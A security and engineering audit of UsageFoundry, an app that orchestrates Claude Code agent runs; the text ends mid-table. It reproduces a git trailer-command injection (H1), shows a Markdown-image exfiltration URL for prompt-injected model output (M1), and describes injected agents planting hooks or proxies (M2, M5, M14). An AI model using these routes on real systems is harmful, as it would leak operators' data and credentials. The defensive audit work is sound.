# UsageFoundry audit

Basis: a read-only audit of 22 areas, with an independent verification pass on most findings. Almost everything was read from code and docs, not run. The exceptions are the build-verify area, which ran `npm ci`, typecheck, tests and 7 builds in a scratch copy, and a handful of scratch reproductions (git trailer command, E2BIG, null JSON line, regex timings, wikilink resolution, `npm audit`). Where a finding was only measured and never independently re-verified, it is marked **(measured-only)**. Dates are as of 2026-12-03.

## TL;DR

**What it is.** A self-hosted Next.js 15 / TypeScript / SQLite app, shipped as one Docker container. It does two things.
- It reads Claude Code's local transcripts to show subscription usage against the 5-hour and weekly windows.
- It orchestrates headless `claude -p` runs against mounted repositories: budget guards, git-worktree isolation, a landing/merge queue, workflows and schedules, a chat orchestrator, a task board, and optional Codex/local-model providers.

It is far more a run-orchestration platform than a usage meter. The meter code is about 2% of the non-test source.

**Verdict.** The engineering is unusually disciplined for a 3.5-month-old, agent-written codebase.
- Unknowns are modelled as unknown, never as zero.
- Concurrency and kill paths are reasoned and tested.
- Boot refuses unsafe config.
- Docs record why decisions were made, and they keep an honest "not yet verified" list.

No critical defect was found. The problems fall into four groups:
1. A handful of real security and supply-chain gaps.
2. Failure-path edges in the run engine.
3. Structural weight: monolith modules, import cycles, and documentation as large as the source.
4. Operational and product gaps that matter to a first-time operator.

**The 5 things to tell the creator**
1. **Repo-chosen git config can still execute commands in the app's own git (H1).**
   - `trailer.<x>.command` in `.git/config` runs inside `git interpret-trailers` and `git commit --trailer`. The app calls both after every isolated cycle and on Commit/Land.
   - This is the exact class the neutraliser machinery exists to stop, and it was reproduced on the image's git 2.39.5.
   - The project's own docs list the key in the post-run detector, but it is not blocked beforehand.
2. **The shipped lockfile has a critical `next` advisory, and the CI gate and docs disagree about it (H2).**
   - `next` 15.5.24 sits in a critical range (image-optimizer RCE plus others). The fix is an in-range patch bump to 15.5.29.
   - The CI `npm audit --audit-level=critical` step exits 1 today, and three documents describe three different states.
   - `next build` also failed 3 of 7 clean builds on a TDZ error, on a module cycle through `orchestrator.ts` (H3, measured-only).
3. **Several trust boundaries are weaker than the docs' headline suggests.**
   - Backups are written outside the root-only `/data` into an agent-owned directory.
   - The operator's host `~/.claude` is writable by agents, so hooks can be planted.
   - Chat markdown auto-fetches remote images, a zero-click exfiltration channel with no `img-src` policy.
   - The chat child's only restraint is its system prompt, with `bypassPermissions` and a write-capable GitHub token.
   - `save_template` lets a chat turn rewrite prompts that unattended schedules later run.
   - No-auth mode has no cross-origin protection.
4. **The documentation has become a liability as well as an asset.**
   - About 8.6 MB of markdown sits beside about 8.9 MB of production TypeScript.
   - Single paragraphs run 5-15 KB, 8 files break the project's own 20 KB cap, and line-number citations rot.
   - A doc that tells maintainers to read it before editing `budget.ts` describes a `guardFraction` algorithm that was removed in August.
   - CLAUDE.md still calls the 273-file, ~145k-line, 6,197-case suite "a deliberately short list of pure functions".
5. **Structure and process.**
   - `orchestrator.ts` is 14,007 lines (47% comments, 181 exports) inside a 12-module import-cycle component. `workflows.ts` is 8.7k lines. `src/lib` is flat.
   - There is one human committer (11%), no tags, releases, changelog or SECURITY.md.
   - The in-app updater installs whatever is on `main`, as root in the container.
   - There is no linter, no UI interaction test, and CI never boots the image.
   - The product's central credential use (reading the CLI's OAuth token and calling an undocumented endpoint with it) has no stated position on Anthropic's terms.

## What the project is and how it is structured

**Shape**
- A single-process daemon plus dashboard. `src/instrumentation.ts` (406 lines) starts the orchestrator, schedulers and sweepers inside the Next server process.
- State lives in one SQLite file (better-sqlite3, WAL), plus roughly 94 `globalThis.__uf*` keys for long-lived module state.
- A heartbeated lock file (`serverLock.ts`) enforces a single writer.
- The container starts as root and drops every agent child to the operator's uid (`privsep.ts`), with an env-denylist, argv arrays (never a shell), and an opt-in bubblewrap sandbox.

**Measured numbers**
- **Code size:** about 355k lines of TypeScript in `src/` (about 210k production, about 145k tests). That is 1,833 tracked files, 880 of them markdown.
- **Layout:** `src/lib` has 222 production modules and 222 test files in one flat directory (plus `mcpTools/`). There are 95 route handlers, 26 pages and 125 `"use client"` files.
- **Dependencies:** 4 runtime dependencies (better-sqlite3, next, react, react-dom). The lockfile has integrity hashes on all 135 entries.
- **Docs:** `docs/` has 403 files (4.7 MB), including 292 under `docs/agent` and 95 under `docs/verification`. `proposals/` has 303 files. Markdown totals about 8.6 MB against about 8.9 MB of production TS. README is 1,156 lines and `.env.example` is 797 lines, 91% comments.
- **History:** 3,568 commits from 2026-08-10 to 2026-12-03. 3,180 (89%) are by the in-app "UsageFoundry Agent", 369 by one human. The busiest day had 300 commits. There are no tags.
- **Largest files (non-test):**
  - `orchestrator.ts` 14,007 (47% comments, 181 exports, 71 imports, 545 commits touching it)
  - `workflows.ts` 8,664
  - `apiTypes.ts` 6,115 (hand-maintained DTO mirror, imported by 188 modules)
  - `db.ts` 3,836 (a `migrate()` of about 3,100 lines with about 139 `addColumn` calls)
  - `workflowGraph.ts` 3,457
  - `WorkflowEditor.tsx` 3,367
  - `chat.ts` 3,106
  - `ChatPanel.tsx` 3,068
  - `runs/new/page.tsx` 2,871
  - 45 files exceed 1,500 lines.
- **Decomposition is under way.** `orchestrator.ts` went from 17.1k lines (2026-11-10) to 14.0k. `startRun` went from 2,711 to 41 lines around named phases. `workflows.ts` went from 11.3k to 8.7k.
- **Build and tests**
  - **Typecheck:** passes in 7.7 s.
  - **Suite:** 6,197 tests in 1,117 suites. 6,180 pass, 0 fail and 17 skip in about 84 s wall, once a git identity exists. Two full runs gave identical totals and no flakes.
  - **Build:** 4 of 7 builds succeeded in 32-45 s. Shared first-load JS is 103 kB, the largest page is 165 kB, and the standalone bundle is 90 MB.
  - **Strictness:** `strict: true`, 0 `@ts-ignore`, 0 typed `any`, 0 TODO/FIXME in non-test source. There is no ESLint or Prettier.
- **Client/server boundary:** a transitive scan of all 125 client files found none reaching a `node:` builtin.

**Honest architectural reading**
- Three tiers are tangled in one process, one image and one nav.
  1. A read-only usage meter.
  2. A guarded run orchestrator with isolation, landing, workflows and schedules.
  3. A set of opt-in subsystems: Dreaming, Knowledge, Codex, local/Pi models, stacks, TokenEconomizer, updater, Discord relay, operator MCP. Dreaming and several others are default-off but always present in nav, image and docs.
- The provider abstraction (`CycleAdapter`) has three fields. In practice provider branching is spread through the code as 130+ string comparisons across about 40 files (M11).
- `orchestrator.ts` is also a shared-helper hub (70 importing modules) and sits in a 12-module strongly connected component. That component spans `chat`, `chatProposals`, `diff`, `review`, `tasks`, `taskComments`, `taskRelease`, `vaultPointer` and three stream parsers. It is held together by convention and 10 dynamic `import()` calls.
- Single-process, single-writer is a deliberate and documented ceiling. All agent stdout parsing, watchdogs, SSE, SQLite and synchronous git probes share one event loop.

## Strengths

- **Concurrency is designed, not hoped for.**
  - The folder claim is a synchronous check-then-insert with a written reason why one `await` would break it.
  - Promotion is a conditional `UPDATE ... WHERE status='queued'`.
  - A heartbeated lock plus pure unit-tested verdict functions enforce one writer.
- **The kill and shutdown path is single and well reasoned.**
  - SIGINT, then SIGTERM, then SIGKILL, with a first-wins interrupt and four distinct kinds.
  - A silence-based watchdog, and shutdown reconciliation that keeps spend accounting honest.
- **Money handling avoids optimistic zeros.**
  - Unknown readings stay `null`.
  - There are separate display and guard figures (`costUSD` vs `costGuardUSD`).
  - Unknown model ids resolve to unknown rather than borrowing a predecessor's rate.
  - Refunds are bounded by counters.
  - Every limit is enforced server-side.
- **Secure-by-default boot.**
  - It refuses to start without `UF_AUTH_TOKEN`.
  - It binds 127.0.0.1.
  - It checks `DATA_DIR` by writing to it.
  - There is a default-deny edge gate whose every exemption is paired with an in-route check.
  - Login limiting is race-safe and durable. The CSRF reasoning is correct, and the auth surface has strong tests (30 in the login route alone).
- **Git handling is very hardened.**
  - There is no shell anywhere, and one git wrapper clears fsmonitor, hooks, signing programs and filter/merge drivers.
  - Merges are handed a proved SHA, and the operator's tree is never `reset --hard`.
  - Branch deletion is compare-and-swap.
  - The merge queue has one worker per repository.
- **Containment and credentials.**
  - Path containment is checked lexically and by realpath, and fails closed.
  - Children are privilege-dropped at every spawn site checked.
  - MCP capabilities are in-memory, constant-time compared, per-turn, and revoked when the turn is decided.
- **Operations.**
  - `VACUUM INTO` backups verified by `integrity_check` and row counts, with a restore that moves the old files aside.
  - The updater never mounts the Docker socket, fingerprints the whole resolved compose file, backs up first and rolls back.
- **Tests exercise reality.** Real SQLite, real git repositories (about 50 files) and stub CLI scripts (about 33). Harnesses pin `CLAUDE_BIN` to a non-existent binary so a regression cannot bill. A custom reporter catches suites that fail outside any test, and there is a browser smoke pass for every page.
- **Frontend baseline.** Markdown renders as React nodes with a scheme allowlist and no raw-HTML path. Polls re-arm on settle. There is a skip link and keyboard-operable canvas, and a "work cycle" copy rule is honoured in the UI.
- **Documentation culture.** Comments say why. Decisions carry measurements, dates and incident references. "Not yet verified" lists are specific and name the command that would settle each item (459 open items). Link hygiene is excellent: 2 broken of 2,377. More than 25 spot-checked doc claims matched the code.
- **Small, pinned dependency surface.** CLIs are pinned by ARG, gh/uv are checksum-verified, TokenEconomizer is pinned by commit SHA, and there is no `curl | sh`.

## Findings by severity

Merged across areas; locations are the best-evidence set. "Verified" means an independent re-trace agreed. Severity is the audit's final rating after verification, which often lowered the original claim.

### High

**H1. Trailer commands planted in `.git/config` run in the app's own git calls.**
- *Where:* `src/lib/git.ts:192-211` (gitArgs has no trailer pin), `git.ts:560-578` (`interpret-trailers` in `UNPROBED_SUBCOMMANDS`), `runTrailers.ts:310`, `landResolve.ts:298-300`, `land.ts:552`, `orchestrator.ts:4550-4591, 10424`, `gitDirWatch.ts:269-272`.
- *Why it matters:*
  - The threat model says a work cycle can write the real `<repo>/.git/config`, and repository-chosen commands must never run in the app's git.
  - `trailer.<name>.command` is such a command.
  - The app calls `git interpret-trailers --trailer ...` at the end of every isolated cycle, and `git commit --trailer ...` for Commit, squash land and land-past-squash.
  - The docs record git 2.39.5 running the command (that is why it was added to the post-run detector), but the detector only reports at a run's terminal status, after the stamp has already run.
  - The result is a server-side git child, at the operator's uid and outside the sandbox, executing agent-chosen code.
- *Evidence:* reproduced twice on the image's git 2.39.5. `git config trailer.x.command 'touch PWNED...'` then `interpret-trailers` or `commit --trailer` created the file. Two verifiers confirmed; one argued "high" slightly overstates it because it still needs an agent that can write `.git/config`, which the model already concedes.
- *Fix:* stop using git's trailer machinery on repository-controlled config. The trailers are fixed lines, so append them in JS (`trailerParagraph` already exists) and use `commit -m` / `commit-tree`. Or extend the neutraliser to blank every `trailer.*.command` and `.cmd` via `--config-env` and drop `interpret-trailers` from the unprobed set. Add a failing-first test like the filter-probe ones.

**H2. Shipped `next` 15.5.24 is in a critical advisory range, and the CI gate and docs describe three different realities.**
- *Where:* `package-lock.json:1696` (next 15.5.24, sharp 0.35.4), `package.json:19-20` (`^15.5.4`), `.github/workflows/ci.yml:128-163`, `README.md:1089-1094`, `HEALTH-CHECK.md`, `proposals/GapRegister/03-growth.md:370-380`, `src/middleware.ts:244`, `next.config.ts`.
- *Why it matters:*
  - `npm audit` (run by four separate reviewers) reports 3 vulnerabilities, 1 critical and 2 high.
  - The critical is `next <=15.5.28` with 7 advisories, including GHSA-2464-fhr4-w9xw (unauthenticated RCE in the image-optimizer with SVGs), cache poisoning, a Server Actions DoS and an Edge-runtime HttpOnly cookie exposure. The highs are `sharp <0.35.5` and `source-map-js`.
  - `npm audit --audit-level=critical`, which is the CI gate, exits 1.
  - The ci.yml comment still justifies "three accepted high advisories until next@16", README repeats it, HEALTH-CHECK says they were cleared on 2026-08-28, and the GapRegister says 0 vulnerabilities.
  - The lockfile has not moved since August, and there is no Dependabot/Renovate.
  - The in-range fix (15.5.29, published 2026-11-03) is a lockfile bump, not the major the comments say is required.
  - *Exploitability is untested.* `/_next/image` is excluded from the auth matcher and `public/icon.svg` ships. The app binds loopback by default and requires a token.
- *Fix:* `npm update next sharp` within the existing range, rebuild, refresh the three stale texts, and add scheduled audit/bump automation. Consider `images: { unoptimized: true }` since nothing uses `next/image`. Decide deliberately whether `/_next/image` should sit behind the gate.

**H3. `next build` fails intermittently on a module-initialisation error (measured-only, no independent verification pass).**
- *Where:* `src/lib/tasks.ts:5`, `taskComments.ts:4`, `taskRelease.ts:2`, `src/app/api/tasks/[id]/comments/route.ts`, `orchestrator.ts`.
- *Evidence:* 3 of 7 clean builds died while collecting page data for `/api/tasks/[id]/comments` with `ReferenceError: Cannot access 'i' before initialization`. The sequence was: first build FAIL, rerun on a leftover `.next` PASS, then five clean builds PASS, FAIL, PASS, PASS, FAIL. It reproduced on a 30-core box, so it is not memory pressure.
- *Cause:* a TDZ error of this kind comes from a circular import. A static scan independently found the 12-module SCC (see M12), and the failing route sits on it. The exact triggering edge was not identified.
- *Why it matters:* `docker compose up --build` and CI both run the same build, so both can fail at random and a rerun hides the cause. `db.ts:7-14` already records an earlier NaN-constants incident from the same class.
- *Fix:* break the cycle where cheapest (`tasks.ts` only needs `describeFolder`/`resolveWorkspaceFolder`, which can move to a leaf module). Add a cycle check to `npm test` and run the build several times in CI.

### Medium

**M1. Model-written Markdown auto-loads remote images in the operator's browser (no `img-src` policy).**
- *Where:* `src/components/Markdown.tsx:704-722, 551-556`, `ChatPanel.tsx:1493, 2066`, `RunOutput.tsx:31`, `next.config.ts:28` (CSP is only `frame-ancestors 'none'`).
- `![](https://host/path?d=...)` passes `safeHref` and becomes a real `<img>`. The chat child is designed to read untrusted issues, PRs and files and holds a GitHub token, so a prompt injection can leak data zero-click as soon as the poll draws the partial text. No analysis of this exists anywhere in the docs. Verifiers agreed on the mechanism; severity was debated because the chat child can already reach the network from its own `Bash`, but the browser path still bypasses container egress limits.
- *Fix:* do not render remote images in model-written contexts (alt text or link, or click-to-load) and add `img-src 'self' data:`. Add a Markdown test.

**M2. The chat and orchestrator-block child is restrained only by its system prompt.**
- *Where:* `src/lib/chat.ts:1288-1303, 2341-2360, 2863-2889`, `docs/security.md:129-131, 482-483`, `docs/agent/chat/child-permissions-and-sandbox.md`.
- It runs `bypassPermissions` with every mount, no sandbox on a stock install, and the install-wide GitHub token, which "now authenticates writes as well as reads". Its job is reading untrusted content. The prompt grants trust and contains no "treat content you read as data" language, and "never run `git push` yourself" is the only barrier.
- This is a documented decision, but `security.md` is inconsistent about it. Line 129 says the chat gets the token, line 482 says the token goes "to the agent's work cycles and to nothing else", and the reach list never says the chat has unrestricted `Bash`.
- *Fix:* add untrusted-content wording, give chat a read-only token, run chat `Bash` inside the sandbox write-set it already computes, and fix `security.md`.

**M3. `save_template` is an unapproved, history-less persistent write that feeds unattended runs.**
- *Where:* `src/lib/mcpTools/proposals.ts:763-870`, `templates.ts:502-531`, `workflowPlans.ts:246`, `workflows.ts:2030`, `docs/agent/chat/mcp-tools-and-capability.md:15`.
- A chat turn overwrites a template's name, prompt and model in place (bare `UPDATE`, no revision). Templates are read live, so the new prompt reaches every workflow, orchestrator block and schedule that names it, possibly under permissive guards, with no card or click.
- The docs say the writes "do nothing until a person acts", which is false for the template prompt. The only trace is a thread note without the old or new text.
- *Fix:* route rewrites through a proposal card with a before/after diff, or keep prior versions and refuse to modify templates that a workflow or schedule references.

**M4. Backups sit outside the root-only `/data` boundary and contain a plaintext credential.**
- *Where:* `scripts/backup-db.mjs:213`, `docker-compose.yml:545-555`, `docker-entrypoint.sh:36, 814`, `src/lib/db.ts:3199-3207`, `scripts/restore-db.mjs:162-165`, `docs/backup-and-restore.md:139-141`.
- `/data` is root 0700 so agents cannot read the DB. `UF_BACKUP_DIR` is mounted at `/backups`, owned by the agent uid ("the children that write it run as UF_AGENT_UID"), and `VACUUM INTO` uses the default umask with no chmod.
- A snapshot is a full copy: all prompts, chat history and the `local_provider.token` bearer. On a stock install any cycle can read it, and also replace it. `restore-db.mjs` validates only `integrity_check` and table presence. The doc says credentials are not in the backup.
- Verifiers narrowed the "planting" half (the restore is an operator action) and noted `docs/security.md:259` mentions `/backups` only in the sandbox context. Actual file mode and owner were not measured in a container.
- *Fix:* chmod 0600 on snapshots, a root-owned backup directory with copy-out, and a documented statement of what a snapshot contains. Consider encrypting or blanking the local token.

**M5. Default install lets a prompt-injected agent plant hooks in the operator's host `~/.claude/settings.json`.**
- *Where:* `docker-compose.yml:433`, `docs/install.md:272-277`, `docs/security.md:88-171, 354-379`, `docs/verification/security-and-sandboxing-claude-home-lock.md:79-83`, `.env.example:596-641`.
- The operator's real `~/.claude` is bind-mounted read-write and owned by the agent uid. Agent `Bash` can write it, and the host's own Claude Code reads it.
- The only closure, `UF_LOCK_CLAUDE_HOME=1`, is opt-in, covers one file and one directory (plugins, skills, commands and agents under `~/.claude` stay agent-writable), and by the project's own account "has never run in a container".
- Verifiers noted most of this is disclosed. The remaining gap is that it is not in the "what an agent can still reach" list, and the host-persistence consequence is not stated.
- *Fix:* add it to the reach list, verify the lock end to end, and consider mounting a dedicated config directory instead of the operator's real home.

**M6. With `UF_ALLOW_NO_AUTH=1` there is no cross-origin or Host protection, so any web page can drive the app, and so can the agents.**
- *Where:* `src/middleware.ts:104-105`, `src/lib/http.ts:92-109`, `src/components/shell/AppShell.tsx:361-376`, `docs/security.md:422-433`, `README.md:70-77`.
- The first statement of the middleware returns `next()` when no token is set, so `crossOriginRefusal` never runs. A cross-origin `text/plain` POST to `/api/runs` needs no preflight, and `readJsonObject` parses JSON without checking `Content-Type`.
- The authors' own threat model names the localhost dev-server page. The banner and README frame the risk only as "anyone who can reach the port". Agents in the same container can also reach loopback.
- *Fix:* keep the origin and Host checks even with auth off, require `Content-Type: application/json` on mutating routes, and update the banner and docs.

**M7. The server lock treats any lock carrying our own pid as ours.**
- *Where:* `src/lib/serverLock.ts:148-166`, `serverLock.test.ts:75-82`, `docs/agent/concurrency-and-ownership/server-lock.md`.
- `lockVerdict` returns "claim" when `lock.pid === self.pid`, before checking heartbeat freshness or owner liveness. Pids are namespace-local, and every container from this image starts node under tini with a very similar pid. A second container on the live volume could therefore claim immediately and run the boot reconcilers over the first server's live runs, and the first would stand down within a beat.
- The test itself uses pid 7 for both the restart and stranger cases. The pid rule is documented, but the cross-namespace case is not discussed. Not reproduced with two containers.
- *Fix:* record hostname or a boot id in the lock and treat equal pid as ours only when it also matches, or drop the shortcut and use the observe path.

**M8. The app uses the CLI's OAuth token itself; there is no stated position on Anthropic's terms. (Risk to check, not a code bug.)**
- *Where:* `src/lib/planUsage.ts:46, 78-99, 233-246`, `account.ts:52-67`, `modelDiscovery.ts:97`, `docs/limits-and-accuracy.md:136`, README.
- The app reads `claudeAiOauth.accessToken` and sends it as a bearer to the undocumented `/api/oauth/usage` (and `/v1/models` with an oauth beta header) from a non-CLI process, with no identifying User-Agent. The Codex path deliberately avoids this and delegates to `codex app-server`.
- Separately, the product's core pitch is unattended, scheduled, many-concurrent use of a Pro/Max subscription (README sizes "roughly 25 concurrent runs"). No document checks this against current plan or acceptable-use terms, and none says which auth mode suits fleets.
- No reviewer could read Anthropic's current terms, so the exposure is unverified. Several verifiers rated it lower than "high".
- *Fix:* the creator should check the current terms, and add a plain-language "terms and risk" section. Consider making the usage read opt-in, or sourcing percentages through the CLI.

**M9. Wikilinks with a folder path resolve to the wrong note.**
- *Where:* `src/lib/knowledge.ts:987-1013`, `knowledge.test.ts:109-125`.
- `resolveTarget` tries `byName` (basename) before `byPath`. `[[Terraform/State]]` matches a root-level `State.md` and loses to it. Reproduced in a scratch copy, and two verifiers confirmed. It skews edges, backlinks, orphan and broken-link counts, and feeds `vaultTopics` and `projectNotePaths`. The existing test happens to name the shallower note.
- *Fix:* when the key contains `/`, try `byPath` suffix match first. Add a test where the deeper note is the target.

**M10. The doc a maintainer is routed to before editing `budget.ts` describes a removed guard algorithm.**
- *Where:* `docs/agent/budgets-and-guards/enforcement-modes.md:11`, `src/lib/budget.ts:34-42`, `windows.ts:900-946, 1040-1067`, `docs/agent/metering/pricing.md`.
- Both say `guardFraction` takes the max of the provider percentage and the derived (typed-ceiling) reading. Commit c54825f2 (2026-08-15) replaced that with the provider percentage carried forward by post-fetch spend, with the typed ceiling deliberately absent. `metering/pricing.md` says "do not put `derived.guardFraction` back", which contradicts the budgets doc. Two verifiers confirmed.
- This is the highest-cost doc drift because the re-introduced `max(plan, derived)` form was measured at 2.4x to 24x inflation. It is also evidence the other multi-KB "invariant" paragraphs may be stale, since nothing checks them against code.
- *Fix:* rewrite both, and add an assertion that pins the one-line definition.

**M11. The provider abstraction is much thinner than its comments claim.**
- *Where:* `src/lib/orchestrator.ts:7405-7436` (CycleAdapter: `bin`, `buildArgs`, `parseLine`), plus :7233, 7626, 7675, 7958, 10102.
- The CODEX_ADAPTER comment says those three fields are "the whole of the difference" between providers. In practice there are 6 adapter-identity checks and 56 `provider ===` lines in `orchestrator.ts` alone. Across about 40 non-test files (including `review.ts`, `workflows.ts`, `budget.ts`, `chatProposals.ts`, `modelDecider.ts` and UI pages) there are about 133. A forgotten branch fails silently ("looks like a local run that worked").
- *Fix:* move per-provider behaviour to capability fields on the adapter, and correct the comment meanwhile.

**M12. Monolithic modules and import cycles.**
- *Where:* `orchestrator.ts` (14,007 lines; `buildCycle` 752, `decideCycleOutcome` 537, `runIteration` 431, `ensureWorktree` 340, `reopenRun` 337; `cycleInvocation.buildArgs` 616), `workflows.ts` (8,664, 35% comment, functions of 230-370 lines), `chat.ts`/`ChatPanel.tsx`, `db.ts` `migrate()`.
- *Cycles:*
  - One 12-module SCC, with direct two-way cycles `orchestrator<->chat`, `orchestrator<->tasks` and `orchestrator<->diff`.
  - 10 dynamic imports and one `require("./workflows")` dodge it. One comment (`orchestrator.ts:101-107`) is stale about which modules share the shape.
  - Many importers use general helpers that live in the orchestrator (`getRun`, `describeFolder`, `promptArgs`, `signalTree`, `agentGitEnv` and more). Verifiers corrected some listed examples: some helpers live elsewhere already.
- *Hand-held invariants:*
  - Nine `state.iterations -= 1` sites (ten by one verifier's count) plus five other refund counters, each with its own cap. A new refund path that forgets its counter is an unbounded-spend bug that typechecks.
  - `setStatus` builds its UPDATE from `Object.keys(patch)` with no transition table.
  - String-keyed globals (`runLoopsEnded.ts` reads `__ufRunLoops` as `Map<string, unknown>`).
- Verifiers confirmed the numbers, but rate the impact as inferred rather than demonstrated, and decomposition is visibly ongoing.
- *Fix:* continue extraction. Move helpers to leaf modules (`graph.ts`, `mounts.ts`), centralise refunds in a `refundCycle(kind)`, add a `RunStatus` transition table, and add a cycle check to CI.

**M13. No interaction-level UI tests; the browser smoke is not in CI (acknowledged).**
- No jsdom, Testing Library, Playwright or axe. The 19 `*.test.tsx` use `renderToStaticMarkup`. `smoke-pages` asserts load only and is not in `npm test` or CI.
- The riskiest code (poll/ticket/SSE state machines in 1.5-2.4k-line components) is exactly what is uncovered. GapRegister F5 and `interface-defects.md` ("Class C is covered by nothing here, deliberately") already admit it.
- *Fix:* a small jsdom or Playwright layer for the few state machines that matter, plus an optional CI job for smoke and axe.

**M14. Credentialed push/fetch/ls-remote do not pin `http.*` config (documented and accepted; listed for completeness).**
- *Where:* `src/lib/projects.ts:1380-1395`, `landDelivery.ts:954-957`, `childEnvironment.ts:452-480`, `gitDirWatch.ts`.
- A planted `http.proxy` or `sslVerify=false` in the agent-writable `.git/config` is honoured by git calls that carry `githubEnv(token)`. A `CONNECT github.com:443` was observed reaching a local listener. Token capture itself was not demonstrated.
- Both verifiers found this documented as a known, left-open gap.
- *Fix:* refuse to run credentialed calls when local-scope `http.*` keys exist, or override them via `--config-env`, and add `http` to the git-dir watch classes.

### Low

**Run engine and guards**

| ID | Finding | Where | Why / fix |
|---|---|---|---|
| L1 | After the CLI leader exits, nothing sweeps its process group; the SIGTERM/SIGKILL rungs are guarded by `procs.get(id) === child`, so they are skipped. The 2 s exit-then-`finish` also never destroys stdio. | `orchestrator.ts:7793-7800, 7893-7896, 11496-11502` | A backgrounded grandchild that survives SIGINT keeps running in the working tree while the folder and slot go to the next run. Repro'd with a scratch script. Impact depends on whether Claude's own sandbox PID-namespaces tool children (unverified). Fix: sweep the group in `finish`, destroy streams, test group liveness not leader registration. |
| L2 | A work run's prompt has no length bound but travels as one argv element; over about 128 KiB it dies with a bare `spawn E2BIG`, after the cycle is already counted. | `cycleInvocation.ts:1408-1410, 2167`, `orchestrator.ts:5475-5480`, `api/runs/route.ts:274-280` | Chat and Dreaming already bound this and say why; `createRun` does not. Fix: bound it in `createRun`, or pass long prompts by file or stdin. |
| L3 | Stream parsers run in the stdout `data` handler with no try/catch. A literal `null` line makes `ev.type` throw, and a throwing `emit()` aborts parsing mid-chunk. | `orchestrator.ts:7750-7761, 7801-7804`, `streamLine.ts:752-764`, `codexStreamLine.ts`, `piStreamLine.ts`, `runEvents.ts` | An uncaught exception in a listener could take down the process hosting every run (Next's behaviour was not checked), or leave a cycle half-parsed. Verifiers found the process-crash impact overstated. Fix: per-line try/catch plus an object guard, and split the residual buffer at finish. |
| L4 | Ghost `running` rows: `hydrateRunState` sits outside `startRun`'s try, `promoteQueued`'s `.catch(() => {})` carries a false comment, and `closeRun` has no catch. | `orchestrator.ts:11401-11441, 5994-5996, 11191-11328` | A DB or I/O error leaves the row `running` with its folder and a concurrency slot held until the next boot, with no log line. The trigger is narrow (a DB fault). Fix: catch, best-effort `failed` plus `opsLog`, and a sweeper for loop-less running rows. |
| L5 | A throw inside `buildCycle` after `iterations += 1` leaves the cycle charged, the operator's follow-up note cleared, and the taskboard/Pi capability file un-removed. | `orchestrator.ts:9433-9456, 9576, 9684-9689, 10062-10150` | On the default `maxIterations=1`, a pick-up is then refused. The same shape predates the refactor. Not tested. Fix: wrap and refund like `spawnCycle` does. |
| L6 | `vaultPointer.runChild` settles only on `'close'` and kills only the direct child, so a hung search can wedge run start-up and the shared gate slots (concurrency 2). | `vaultPointer.ts:895-942, 1075-1118`, `orchestrator.ts:9027`, `docs/agent/run-lifecycle/endings.md:11` | The repo documents "exit with grace, not close" and applies it elsewhere. The trigger needs a descendant holding the pipes. Fix: settle on exit plus grace, detached group kill, an overall deadline. |
| L7 | One malformed `budget` blob aborts the whole paused-run sweep (and the restart-notice bulk press). | `orchestrator.ts:12096, 13760, 13790` | Silent and fleet-wide, but the app writes the blob itself. Fix: per-run try/catch. |
| L8 | Transient-API retry ladder gives up after about 85 s and ends the run `failed`. | `orchestrator.ts:2128-2160, 2299-2330` | Unattended runs die on outages that outlast 85 s; classification is regex over CLI prose. Fix: a bounded park after the ladder, and a pin-bump test. |
| L9 | Budget guards evaluate against a partial transcript scan (read failures) and carry on with only a log line. | `orchestrator.ts:9122-9132`, `transcripts.ts:1113-1169` | Under-counts window figures when a transcript is unreadable. One verifier found the trace appears elsewhere and the behaviour looks deliberate. Fix: treat it as an unenforceable reading, or document the choice. |
| L10 | Fraction guards: the provider-percentage carry-forward is ill-conditioned (returns the frozen number at 0% or zero baseline; amplifies at a small baseline), and a running fraction guard that becomes unreadable fails open with no notification. | `windows.ts:932-946, 1059-1066`, `calibration.ts:19, 81`, `budget.ts:290-330`, `notify.ts` | A fraction-guarded run can pass its threshold unseen for 5-60 minutes, or be stopped early (e.g. 30% with $1 local at fetch and $2 since gives 90% against about 32% unamplified). The trade-off is partly documented, but the zero-baseline blind spot and the missing alert are not. Other guards still bound spend. Fix: gate on a minimum utilisation or baseline as `calibration.ts` does, and send one rate-limited alert. |
| L11 | Install and workflow dollar limits are admission checks, not reservations (acknowledged). | `orchestrator.ts:9237-9290`, `installBudget.ts:250-262`, `budget.ts:280-286` | Concurrent cycles each get the same headroom; the worst case is the spent amount plus N x headroom, and `install_cost`/`instance_cost` are not live-enforced. Codex and local cycles get no cap. Fix: reserve or divide headroom, or label the setting "stops starting new work at". |
| L12 | No default aggregate dollar cap (documented default). | `settings.ts:1222`, `api/runs/route.ts:395-423`, `schedules.ts:596-607` | `installDailyCostLimitUSD`, plan ceilings and `maxRunCostFactor` ship null. Bounds are per run ($5 form default) and per child. Fix: a first-run prompt or a persistent banner while unset and schedules are enabled. |
| L13 | The cost-outlier baseline ignores model, provider and cycle cap. | `costBaseline.ts:49-55`, `orchestrator.ts:13692-13709` | False stops after a model switch. Default-off and only checked pre-cycle. |
| L14 | "Count sub-agent turns" off also narrows the guard's derived reading, but the copy mentions only the meters. | `LimitsSection.tsx:76-81`, `orchestrator.ts:8050-8052` | Opt-in harm in the opposite direction from the "guard bounded from below" principle. |

**Metering**

| ID | Finding | Where | Why / fix |
|---|---|---|---|
| L15 | The transcript reader buffers each file's whole unread remainder as one string. Over about 512 MiB it throws `ERR_STRING_TOO_LONG` on every scan and the file is permanently excluded; peak memory is 2-3x file size below that. | `transcripts.ts:643-665, 1292` | One huge session understates every window for as long as it is on disk. The failure is surfaced as a floor. Reproduced on Node 22. Fix: chunked reads as `codexRollout.ts` does. |
| L16 | The price table is hand-maintained. The newest rows (Fable/Mythos 5.1, Sonnet 5.5, Haiku 5.5) were never compared with a billed or CLI-reported figure. The cost model also omits fast-mode on unlisted models (priced standard), server-tool fees and any pre-4.6 `[1m]` premium. | `pricing.ts:87-173, 254-273, 336-338`, `otlp.ts:337`, `docs/verification/metering-and-cost.md` | A known id with a wrong rate is detected by nothing, and Claude's own `cost_usd` arrives via OTLP but is never compared. Verifiers noted run guards use the cost estimate more narrowly than claimed. Fix: join OTLP cost to transcript cost per model and flag drift above about 2%. |
| L17 | No canary for transcript format drift: renamed usage fields become zero tokens priced $0 with no banner, and a missing `requestId` falls back to a random key. | `transcripts.ts:424-458, 478-492, 536` | After a CLI update the dashboard and derived guards could drift to $0 quietly. Fix: count seen, accepted and zero-token records and warn on a threshold. |

**Database and operations**

| ID | Finding | Where | Why / fix |
|---|---|---|---|
